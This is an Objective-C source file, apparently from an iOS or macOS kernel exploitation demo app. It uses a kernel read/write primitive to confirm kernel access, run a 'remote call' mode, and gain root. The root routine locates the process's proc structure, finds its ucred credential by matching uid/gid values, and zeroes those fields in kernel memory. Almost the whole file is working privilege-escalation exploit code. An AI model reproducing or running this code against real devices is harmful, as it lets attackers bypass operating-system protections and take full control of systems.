#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <string.h>
#import <unistd.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}

#pragma mark - ROOT (data-only credential patch)

static BOOL RootReadBytes(uint64_t address, void* output, size_t size) {
    return krw_kreadbuf(address, output, size) == KRWStatusOK;
}

static uint32_t RootWord(const uint8_t* bytes, size_t index) {
    uint32_t value = 0;
    memcpy(&value, bytes + index * 4, sizeof(value));
    return value;
}

// Zero `length` bytes starting at `address` while preserving every other byte
// in the touched aligned 8-byte words (krw_kwrite64 writes whole words).
static BOOL RootZeroRange(uint64_t address, size_t length) {
    uint64_t start = address & ~UINT64_C(7);
    uint64_t end = (address + length + 7) & ~UINT64_C(7);
    for (uint64_t aligned = start; aligned < end; aligned += 8) {
        uint64_t word = 0;
        if (!RootReadBytes(aligned, &word, sizeof(word))) return NO;
        uint64_t updated = word;
        for (size_t i = 0; i < 8; ++i) {
            uint64_t byte = aligned + i;
            if (byte >= address && byte < address + length) updated &= ~(UINT64_C(0xff) << (i * 8));
        }
        if (updated != word && krw_kwrite64(aligned, updated) != KRWStatusOK) return NO;
    }
    return YES;
}

// Walk every 8-byte slot of the proc object looking for a kernel pointer whose
// target starts with the ucred layout: three consecutive u32 == uid
// (uid/ruid/svuid) followed later by two consecutive u32 == gid (rgid/svgid).
// The offsets are found by value, so no build-specific struct offsets are
// assumed. Only the matched uid/gid fields are zeroed.
static BOOL RootPatchCredential(uint64_t proc, uid_t uid, gid_t gid, uint64_t* credOut, uint32_t* uidOffOut, NSString** reason) {
    uint8_t procBytes[0x1000];
    if (!RootReadBytes(proc, procBytes, sizeof(procBytes))) {
        if (reason) *reason = @"read proc failed";
        return NO;
    }
    const size_t credSize = 0x100;
    const size_t words = credSize / 4;
    for (size_t off = 0; off + 8 <= sizeof(procBytes); off += 8) {
        uint64_t raw = 0;
        memcpy(&raw, procBytes + off, sizeof(raw));
        uint64_t candidate = RCDemoPointerForAccess(raw);
        if (!candidate || !RCDemoKernelPointer(candidate)) continue;
        uint8_t cred[0x100];
        if (!RootReadBytes(candidate, cred, sizeof(cred))) continue;
        for (size_t k = 0; k + 3 <= words; ++k) {
            if (RootWord(cred, k) != (uint32_t)uid || RootWord(cred, k + 1) != (uint32_t)uid || RootWord(cred, k + 2) != (uint32_t)uid) continue;
            for (size_t j = k + 3; j + 2 <= words; ++j) {
                if (RootWord(cred, j) != (uint32_t)gid || RootWord(cred, j + 1) != (uint32_t)gid) continue;
                if (!RootZeroRange(candidate + (uint64_t)k * 4, 12)) continue;
                if (!RootZeroRange(candidate + (uint64_t)j * 4, 8)) continue;
                if (credOut) *credOut = candidate;
                if (uidOffOut) *uidOffOut = (uint32_t)(k * 4);
                return YES;
            }
        }
    }
    if (reason) *reason = @"no matching ucred found";
    return NO;
}

void RootRun(void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"root: krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"root: layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      pid_t pid = getpid();
      uid_t uid = getuid();
      gid_t gid = getgid();
      uint64_t proc = 0;
      if (!RCDemoResolveProcByPID(pid, &proc)) {
          DemoLog(@"root: proc resolution failed");
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog([NSString stringWithFormat:@"root: pid=%d uid=%d gid=%d proc=%#llx", pid, uid, gid, proc]);
      NSString* reason = nil;
      uint64_t cred = 0;
      uint32_t uidOff = 0;
      BOOL patched = RootPatchCredential(proc, uid, gid, &cred, &uidOff, &reason);
      if (!patched) {
          DemoLog([NSString stringWithFormat:@"root: %@", reason ?: @"patch failed"]);
          krw_deinit();
          finish(NO);
          return;
      }
      uid_t newUid = getuid();
      gid_t newGid = getgid();
      DemoLog([NSString stringWithFormat:@"root: cred=%#llx uidOff=%#x -> uid=%d gid=%d", cred, uidOff, newUid, newGid]);
      BOOL passed = (newUid == 0);
      if (krw_deinit() != KRWStatusOK) passed = NO;
      finish(passed);
    });
}
